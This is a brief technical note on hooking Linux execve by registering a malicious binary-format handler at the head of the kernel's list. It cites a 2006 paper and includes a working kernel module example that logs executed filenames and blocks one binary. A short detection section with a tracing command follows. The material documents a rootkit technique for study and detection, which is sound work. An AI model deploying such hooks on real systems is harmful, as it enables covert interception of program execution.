## Binfmt handler registration    

This is a method of hooking sys_execve without touching the sys_call_table or patching any function.    

The registration of malicious binfmt handlers appears to have been suggested in the 2006 paper "Registration weakness in Linux Kernel's Binary Formats" by Ignacio Marambio Catán & Jonathan Sarba (Shellcode Security Team) although the register_binfmt() of the time worked differently. In brief the 2006 register_binfmt() would add a new binfmt handler to the head of the list but the current register_binfmt() adds to the tail of the list (after existing handlers like binfmt_elf, binfmt_misc) However insert_binfmt() is an API used exclusively to add to the head of the list. Under the hood both register_binfmt and insert_binfmt call __register_binfmt(linux_binfmt *fmt, int insert) with the insert parameter controlling head or tail of list. 

### Example    

```
static int mybinfmt(struct linux_binprm *bprm)
{
   printk("You fed me %s\n",bprm->filename);
   if(strcmp(bprm->filename, "/usr/bin/id") == 0)
   {
       return -EINVAL; 
   }
   return -ENOEXEC;
}

static struct linux_binfmt ghost_format = {
   .module = THIS_MODULE,
   .load_binary = mybinfmt,
};

int init_module(void)
{
   printk("Loading ghost\n");

   // register_binfmt() adds to the end of the list (after existing handlers) 
   // insert_binfmt() adds to the head of the list. 
   insert_binfmt(&ghost_format);
   return 0;
}

void cleanup_module(void)
{
    printk(KERN_ALERT "Unloading ghost\n");
    unregister_binfmt(&ghost_format);
}
```

### Detection    

Head position is more suspicious than tail(?) 

```
trace-bpfcc '__register_binfmt "%d" arg2' 
```

Can also walk list of handlers and count. 